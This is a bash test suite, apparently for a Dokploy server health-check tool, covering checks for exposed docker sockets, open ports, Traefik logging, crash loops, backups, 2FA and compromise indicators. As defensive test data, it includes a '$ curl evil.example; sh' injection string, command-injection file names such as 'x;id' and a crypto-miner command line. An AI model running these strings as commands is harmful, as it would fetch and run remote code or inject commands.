		healthy && append ps c4 && append containers "C|c4|0|0|\"2026-01-01T00:00:00Z\"|\"running\"||\"/$name\"|\"x\"|\"local\"||\"/nonexistent\"|\"host\"|||||" \
			'M|c4|"/var/run/docker.sock"|false' 'P|c4|"5432/tcp"|{"HostIp":"0.0.0.0","HostPort":"5432"}' 'P|c4|"3000/tcp"|{"HostIp":"0.0.0.0","HostPort":"3000"}'
		expect docker-sock warning "$label: /var/run/docker.sock, has a port open on all interfaces"
		expect published-ports warning "5432/tcp on all interfaces: PostgreSQL, $label\",\"3000/tcp on all interfaces: $label\",\"$label uses the host network"
		change containers '/^C\|c4/s/running/restarting/'
		expect crash-loops warning "$label: restarted 0 times"
	done
	# Dokploy up to 0.31 ran its monitoring as a plain container.
	healthy && append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/dokploy-monitoring"|"dokploy/monitoring:latest"|"local"||"/nonexistent"|"host"|||||' \
		'M|c4|"/var/run/docker.sock"|true'
	expect docker-sock info "dokploy-monitoring (container): /var/run/docker.sock"
	expect published-ports info "dokploy-monitoring (container) uses the host network"
	write service-image 'dokploy/dokploy:v0.31.9'
	expect docker-sock ok
	expect published-ports ok
	write service-image 'dokploy/dokploy:latest' # the version is in the container then
	expect docker-sock info "dokploy-monitoring (container)"
	write app-package '"version": "v0.31.9",'
	expect docker-sock ok
	# A task is "starting" until its health check succeeds, and a dead node says "running" for ever.
	cp "$FIXTURE/tasks" "$TMP/tasks"
	change tasks '/^svc1/s/\|"running"\|"running"\|/|"running"|"starting"|/'
	expect version-cve ok "running version: 0.31.9 (read from the container"
	append tasks "$(sed -n '/^svc1/{s/"running"|"running"/"shutdown"|"running"/;s/c1$/c9/;p}' "$TMP/tasks")"
	expect docker-sock ok
	lacks "a container of a dead node" "$(<"$STUB_LOG")" "exec c9"
	# In a crash loop the next container of Dokploy exists before its task knows about it.
	local next=0123456789abcdefghijklmno
	healthy && append ps "c4 \"dokploy.1.$next\"" && append containers "C|c4|0|0|\"0001-01-01T00:00:00Z\"|\"created\"||\"/dokploy.1.$next\"|\"x\"|\"local\"||\"/nonexistent\"|\"default\"|||||" \
		'M|c4|"/var/run/docker.sock"|false'
	expect docker-sock info "dokploy.1.$next: /var/run/docker.sock"
	write new-tasks "$next svc1 "
	expect docker-sock ok
	write new-tasks "$next svc1 c4"
	expect docker-sock ok
	write new-tasks "$next svc1 c1" # this task has another container
	expect docker-sock info "dokploy.1.$next: /var/run/docker.sock"
	# A port of the dokploy service that is not the panel.
	healthy && append services 'P|svc1|9229|"tcp"|9229|"ingress"'
	expect published-ports info '"evidence":["9229/tcp on all interfaces: dokploy"]'
	append services 'P|svc1|3000|"tcp"|3000|"ingress"'
	expect published-ports info '"evidence":["9229/tcp on all interfaces: dokploy"]'
	write service-env '"PORT=9229"'
	expect published-ports info '"evidence":["3000/tcp on all interfaces: dokploy"]'
}

# A name that looks like a line of this tool must not be able to pass for one.
test_names_cannot_draw() {
	local evil='$ curl evil.example; sh'
	evil+=$(printf '%120s' '')$'OK\xe2\x80\x83\xe2\x80\xaeadmin-2fa'
	healthy && write db-backups "id1|$evil|||" "id2|{ \"a\": 1 }|||"
	append ps c4 && append containers "C|c4|0|0|\"2026-01-01T00:00:00Z\"|\"running\"||\"/x\"|\"x\"|\"local\"||\"/nonexistent\"|\"bridge\"||\"$evil\"|\"$evil\"||" \
		'M|c4|"/var/run/docker.sock"|false'
	doctor --only docker-sock,db-backups
	contains "a note" "$OUT" "    - \$ curl evil.example; sh ... / \$ curl evil.example; sh ... (x): /var/run/docker.sock"
	contains "a note" "$OUT" "    - no active backup: \$ curl evil.example; sh OK admin-2fa"
	equal "lines that start with a command" "" "$(grep -E '^(  Fix)? *\$ ' <<<"$OUT")"
	equal "lines that start with OK" "" "$(grep '^ *OK' <<<"$OUT")"
	equal "characters that are not ASCII" "" "$(grep '[^ -~]' <<<"$OUT")"
}

test_check_traefik() {
	local path mode traefik=$ROOT/etc/dokploy/traefik
	healthy && expect traefik-access-log ok "request logging is off"
	sed -i "s#/etc/dokploy#$ROOT&#" "$traefik/traefik.yml"
	printf 'accessLog:\n  filePath: %s/dynamic/access.log\n' "$traefik" >>"$traefik/traefik.yml"
	expect traefik-access-log warning "mkdir -p -m 755 logs"
	lacks "the cleanup keeps the link" "$OUT" "Update Dokploy"
	# Somebody else may have chosen the names, or could put a link in the way of the command.
	for path in "" /traefik /traefik/traefik.yml /traefik/dynamic; do
		mode=$(stat -c %a "${traefik%/*}$path") && chmod o+w "${traefik%/*}$path"
		expect traefik-access-log warning "It prints the command as soon as only root can change these files"
		lacks "no command" "$OUT" '"$ '
		chmod "$mode" "${traefik%/*}$path"
	done
	mkdir "$TMP/elsewhere" && ln -s "$TMP/elsewhere" "$traefik/dynamic/logs"
	expect traefik-access-log warning
	lacks "logs is a link" "$OUT" '"$ '
	rm "$traefik/dynamic/logs" && expect traefik-access-log warning '"$ cd'
	cp "$traefik/traefik.yml" "$TMP/traefik.yml"
	for path in "$traefik/dynamic/-rf" "$traefik/dynamic/a b" "$traefik/dynamic/dokploy.yml" "$traefik/dynamic/x;id" "$traefik/dynamic/certificates"; do
		sed "s#filePath: .*#filePath: $path#" "$TMP/traefik.yml" >"$traefik/traefik.yml"
		expect traefik-access-log warning
		lacks "a strange name: $path" "$OUT" '"$ '
	done
	sed "s#filePath: .*#filePath: /usr/lib#; s#directory: .*#directory: /usr#" "$TMP/traefik.yml" >"$traefik/traefik.yml"
	expect traefik-access-log warning "/usr/lib"
	lacks "a directory of the system" "$OUT" '"$ '
	sed "s#filePath: .*#filePath: $TMP/elsewhere/access.log#; s#directory: .*#directory: $TMP/elsewhere#" "$TMP/traefik.yml" >"$traefik/traefik.yml"
	expect traefik-access-log warning "elsewhere/access.log"
	lacks "another directory" "$OUT" '"$ '
	cp "$TMP/traefik.yml" "$traefik/traefik.yml"
	write service-image 'dokploy/dokploy:v0.31.0'
	expect traefik-access-log warning "Update Dokploy to 0.31.1 or later first"
	mkdir "$traefik/dynamic/logs" && ln -s logs/access.log "$traefik/dynamic/access.log"
	expect traefik-access-log ok "outside the directory"
	change containers 's/traefik:v3.8.3/traefik:v3.6.7/' # follows links, see pkg/provider/file/file.go
	expect traefik-access-log warning "Traefik 3.6.7 is too old for the link"
	change containers 's/traefik:v3.6.7/traefik:v3.6.18/'
	expect traefik-access-log ok
	mv "$traefik/traefik.yml" "$traefik/moved.yml"
	expect traefik-access-log skipped "cannot be read"

	healthy && expect traefik-dashboard ok
	append containers 'P|c3|"8080/tcp"|{"HostIp":"0.0.0.0","HostPort":"8080"}'
	expect traefik-dashboard warning "open to everybody on port 8080"
	expect published-ports ok
	sed -i 's/insecure: true/insecure: false/' "$traefik/traefik.yml"
	expect traefik-dashboard info "the insecure API is off"
	change containers '/^C\|c3/s/running/exited/'
	expect traefik-dashboard skipped "no running dokploy-traefik"
	expect traefik-version skipped "no running dokploy-traefik"

	healthy && expect traefik-version ok
	write service-image 'dokploy/dokploy:v0.15.1'
	expect traefik-version skipped "it is not known which Traefik belongs to Dokploy 0.15.1"
	healthy
	change containers 's/traefik:v3.8.3/traefik:v3.8.0/'
	expect traefik-version info "running: 3.8.0, shipped with Dokploy 0.32.0: 3.8.3"
	change containers 's/traefik:v3.8.0/traefik:v3.6.7/'
	expect traefik-version warning
	write service-image 'dokploy/dokploy:v0.29.2'
	expect traefik-version ok
	write service-image 'dokploy/dokploy:v0.30.0'
	expect traefik-version info "Update Dokploy to 0.31.0 or later first"
	change containers 's/traefik:v3.6.7/traefik:v3.6/' && write traefik-version 'Version:      3.6.25'
	expect traefik-version ok
	remove traefik-version
	expect traefik-version skipped "could not be determined"
	change containers 's#traefik:v3.6#example.com/traefik:v3.6#'
	expect traefik-version skipped "an own image"
}

test_check_crash_loops() {
	local i now old=2026-01-01T00:00:00.123Z
	now=$(date -u +%Y-%m-%dT%H:%M:%S.123Z)
	healthy && expect crash-loops ok "3 services and 3 containers looked at"
	for _ in 1 2 3; do append tasks "svc3|\"shutdown\"|\"failed\"|\"$old\"|1|\"x\""; done
	expect crash-loops ok
	append tasks "svc3|\"shutdown\"|\"failed\"|\"$now\"|1|\"task: non-zero exit (1)\""
	expect crash-loops ok # one crash, all replicas are back
	change tasks '0,/^svc3\|"running"/{/^svc3\|"running"/d}'
	expect crash-loops warning "Shop / production / web (shop-web-abc123): 1 failed starts in the last hour, 1 of 2 running (failed, exit code 1: task: non-zero exit (1))"
	healthy
	for _ in 1 2 3; do append tasks "svc1|\"shutdown\"|\"complete\"|\"$now\"|0|\"\""; done
	expect crash-loops critical "dokploy: 3 failed starts"
	touch -d '1 minute' "$ROOT/var/run/docker.pid" # Docker was restarted after that
	expect crash-loops ok
	healthy
	for _ in 1 2 3; do append tasks "svc1|\"shutdown\"|\"failed\"|\"$now\"|0|\"No such container: dokploy.1.x\""; done
	expect crash-loops ok
	# Repaired four minutes ago, after crashes every 20 seconds: no alarm, only a line.
	healthy
	for i in 240 260 280; do append tasks "svc1|\"shutdown\"|\"failed\"|\"$(ago "$i seconds" :%S.1Z)\"|1|\"\""; done
	expect crash-loops info "dokploy: 3 failed starts in the last hour, 1 of 1 running"
	# The same quiet time is nothing for a service that crashes every 5 minutes.
	healthy
	for i in 4 9 14; do append tasks "svc1|\"shutdown\"|\"failed\"|\"$(ago "$i minutes" :%S.1Z)\"|1|\"\""; done
	expect crash-loops critical "dokploy: 3 failed starts"
	# Two replicas that crash at the same moment, every 5 minutes.
	healthy
	for i in 4 4 9 9; do append tasks "svc3|\"shutdown\"|\"failed\"|\"$(ago "$i minutes" :%S.1Z)\"|1|\"\""; done
	expect crash-loops warning "4 failed starts"
	# A service that should run once, like a database migration in a stack.
	for i in none on-failure; do
		healthy && change services "/^S\|svc3/s/\"any\"/\"$i\"/" && change tasks '/^svc3/d'
		append tasks "svc3|\"shutdown\"|\"complete\"|\"$now\"|0|\"\""
		expect crash-loops ok
		append tasks "svc3|\"shutdown\"|\"failed\"|\"$now\"|1|\"\"" # an older attempt
		expect crash-loops ok
		change tasks '/complete/d'
		expect crash-loops warning "0 of 2 running (failed, exit code 1)"
	done
	healthy
	for _ in 1 2 3; do append tasks "svc3|\"shutdown\"|\"failed\"|\"$(date -u -d '20 minutes ago' +%Y-%m-%dT%H:%M:%S.1Z)\"|1|\"\""; done
	expect crash-loops ok # it crashed at first, but it has been running since
	healthy && change tasks '/^svc3/d'
	append tasks "svc3|\"running\"|\"pending\"|\"$now\"||\"no suitable node (host-mode port already in use on 1 node)\""
	expect crash-loops warning "cannot be placed on any node (no suitable node (host-mode"
	healthy && change tasks '/^svc3/d'
	append tasks "svc3|\"shutdown\"|\"rejected\"|\"$now\"|0|\"no such image\""
	expect crash-loops warning "(rejected: no such image)"
	change services 's/^S\|svc3\|2/S|svc3|0/'
	expect crash-loops ok
	# Dokploy itself should not be off, except for a database that it does not use.
	healthy && change services 's/^S\|svc1\|1/S|svc1|0/' && change tasks '/^svc1/d'
	expect crash-loops critical "dokploy: switched off, 0 replicas wanted"
	expect crash-loops critical "docker service scale dokploy=1"
	healthy && change services 's/^S\|svc2\|1/S|svc2|0/' && change tasks '/^svc2/d'
	expect crash-loops critical "dokploy-postgres: switched off"
	write service-env '"DATABASE_URL=postgres://u:p@db.example.com/dokploy"'
	expect crash-loops ok
	healthy && change services 's/shop-web-abc123/dokploy-redis/' && change tasks '0,/^svc3\|"running"/{/^svc3\|"running"/d}'
	append tasks "svc3|\"shutdown\"|\"failed\"|\"$now\"|1|\"\""
	expect crash-loops critical "dokploy-redis"

	healthy && append ps c4 && append containers "C|c4|7|1|\"$now\"|\"restarting\"||\"/app-1\"|\"x\"|\"local\"||\"/nonexistent\"|\"bridge\"||\"P\"|\"E\"|\"app\"|"
	expect crash-loops warning "P / E / app (app-1): restarted 7 times, last exit code 1"
	change containers '/^C\|c4/s/restarting/running/'
	expect crash-loops warning "restarted 7 times\"]"
	change containers "/^C\|c4/s/$now/$old/"
	expect crash-loops ok
	change containers '/^C\|c4/s/"running"\|/"running"|"unhealthy"/'
	expect crash-loops warning "the health check fails"
	healthy && change containers '/^C\|c3/s/running/exited/'
	expect crash-loops critical "dokploy-traefik is exited"
}

test_check_compromise() {
	healthy && expect compromise-signs ok "none of these 22 indicators found, which does not prove that the server is clean"
	mkdir "$ROOT/proc/42" && echo xmrig >"$ROOT/proc/42/comm" && printf 'x\0' >"$ROOT/proc/42/cmdline"
	expect compromise-signs critical 'process 42 is called \"xmrig\"'
	echo kworker >"$ROOT/proc/42/comm" && printf 'kworker\0-o\0stratum+tcp://pool.example.com:3333\0' >"$ROOT/proc/42/cmdline"
	expect compromise-signs critical "process 42 has the command line of a miner"
	healthy && mkdir "$ROOT/root/.orch-lab"
	expect compromise-signs critical ".orch-lab exists"
	healthy && write users-orch-lab 1
	expect compromise-signs critical 'a Dokploy account contains \"orch-lab\"'
	healthy && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/orch-key-inject-1"|"x"|"local"||"/nonexistent"|"bridge"|||||'
	expect compromise-signs critical "container orch-key-inject-1"
	healthy && change containers '/^C\|c2/s/running/exited/'
	expect compromise-signs ok "none of these 21 indicators"
	contains "database part did not run" "$OUT" "the Dokploy accounts were not looked at: the dokploy-postgres container does not run on this node"
	append ps c4 && append containers 'C|c4|0|0|"2026-01-01T00:00:00Z"|"running"||"/dokploy-postgres"|"postgres:16"|"local"||"/nonexistent"|"bridge"|||||'
	expect admin-2fa skipped "dokploy-postgres is a plain container here and not a Swarm service of Dokploy"
}

test_check_disk() {
	healthy && expect disk-space ok "/: 41% used, 57.2 GB free"
	write df '/ 91% 1048576 /' '/var/lib/docker 20% 9999999 /data'
	expect disk-space warning "/: 91% used, 1.0 GB free"
	contains "a stopped app loses its image" "$OUT" "An app that is stopped at the moment needs a new deployment afterwards."
	write df '/ 50% 1048576 /' '/var/lib/docker 97% 1024 /data'
	expect disk-space critical "/data: 97% used, 1 MB free"
	write df '/ 50% 1048576 /'
	expect disk-space skipped "the free space of /var/lib/docker could not be read"
}

test_check_database() {
	local check status checks="dokploy-backup db-backups admin-2fa"
	healthy
	for check in $checks; do expect "$check" ok; done
	write dokploy-backup 't||'
	expect dokploy-backup info "it has not finished a run yet"
	for status in error cancelled running; do # Dokploy sets "cancelled" when it is restarted during a run
		write dokploy-backup "t|$status|2026-12-27T03:00"
		expect dokploy-backup warning "the backup of Dokploy itself does not work"
	done
	contains "the time of the run" "$OUT" "the last run started at 2026-12-27T03:00 UTC and never ended"
	write dokploy-backup "t|done|$(ago '7 days')"
	expect dokploy-backup ok "UTC, 7 days ago"
	write dokploy-backup "t|done|$(ago '20 days')"
	expect dokploy-backup info "UTC, 20 days ago"
	write dokploy-backup "t|done|$(ago '700 days')"
	expect dokploy-backup warning "UTC, 700 days ago"
	write dokploy-backup 'f|done|2026-12-27T03:00'
	expect dokploy-backup warning "switched off"
	: >"$FIXTURE/dokploy-backup"
	expect dokploy-backup warning "there is no active backup"
	for status in error cancelled running; do
		write db-backups "id1|Blog / production / blog (mysql)|volume backup|$status|2026-12-27T03:00"
		expect db-backups warning "0 database(s) without a backup, 1 backup(s) that do not work"
		contains "which backup" "$OUT" "Blog / production / blog (mysql), volume backup: the last run "
	done
	append db-backups 'id2|Shop / production / db (postgres)|||' "id3|a|backup|done|$(ago '700 days')"
	expect db-backups warning "1 database(s) without a backup, 2 backup(s) that do not work"
	contains "without a backup" "$OUT" "no active backup: Shop / production / db (postgres)"
	write db-backups 'id1|a|backup||' "id2|b|backup|done|$(ago '20 days')"
	expect db-backups info "a, backup: it has not finished a run yet"
	write db-backups "id1|a|backup|done|$(ago '1 day')" "id1|a|volume backup|done|$(ago '1 day')" "id2|b|backup|done|$(ago '1 day')"
	expect db-backups ok "all 2 databases"
	: >"$FIXTURE/db-backups"
	expect db-backups ok "all 0 databases"
	write admins '0|0|0'
	expect admin-2fa critical "the first visitor becomes the owner"
	write admins '5|3|2'
	expect admin-2fa warning "2 of 3 owners and admins"
	write admins 'nonsense'
	expect admin-2fa skipped "unexpected answer"

	healthy && write service-env '"DATABASE_URL=postgres://u:p@db.example.com/dokploy"'
	for check in $checks; do expect "$check" skipped "Dokploy uses an external database"; done
	healthy && change containers '/^C\|c2/s/running/exited/'
	for check in $checks; do expect "$check" skipped "does not run on this node"; done
	healthy && write schema.error 'psql: error: connection refused'
	for check in $checks; do expect "$check" skipped "the database query failed: psql: error: connection refused"; done
	healthy && write dokploy-backup.error 'ERROR:  x' && write db-backups.error 'ERROR:  x' && write admins.error 'ERROR:  x'
	for check in $checks; do expect "$check" skipped "the database query failed: ERROR:  x"; done
	healthy && : >"$FIXTURE/schema.error"
	expect admin-2fa skipped "the database query failed: no error message"
	healthy && touch "$FIXTURE/schema.hang"
	doctor --json --only dokploy-backup,db-backups,admin-2fa,compromise-signs
	equal "a database that hangs" 4 "$(grep -c 'the database did not answer within 2 seconds' <<<"$OUT")"
	equal "it is asked only once" 1 "$(grep -c information_schema "$STUB_LOG")"
	healthy && change schema '/deployment.backupId|two_factor/d'
	expect dokploy-backup skipped "another database schema (deployment.backupId is missing)"
	expect db-backups skipped "another database schema (deployment.backupId is missing)"
	expect admin-2fa skipped "another database schema (user.two_factor_enabled is missing)"
}

# --- Consistency of the repository -----------------------------------------------------

test_documentation() {
	local id
	while read -r id _; do
		[[ -n $id ]] || continue
		yes declare -F "check_${id//-/_}" >/dev/null
		contains "README names $id" "$(<README.md)" "| \`$id\` |"
	done <<<"$CHECKS"
	contains "CHANGELOG has this version" "$(<CHANGELOG.md)" "## $VERSION"
	contains "README installs this version" "$(<README.md)" "v$VERSION/dokploy-doctor"
}

for name in $(declare -F | awk '$3 ~ /^test_/ { print $3 }'); do
	[[ $name != *"${1:-}"* ]] || "$name"
done
printf '%s passed, %s failed (bash %s)\n' "$PASSED" "$FAILED" "$BASH_VERSION"
((FAILED == 0))
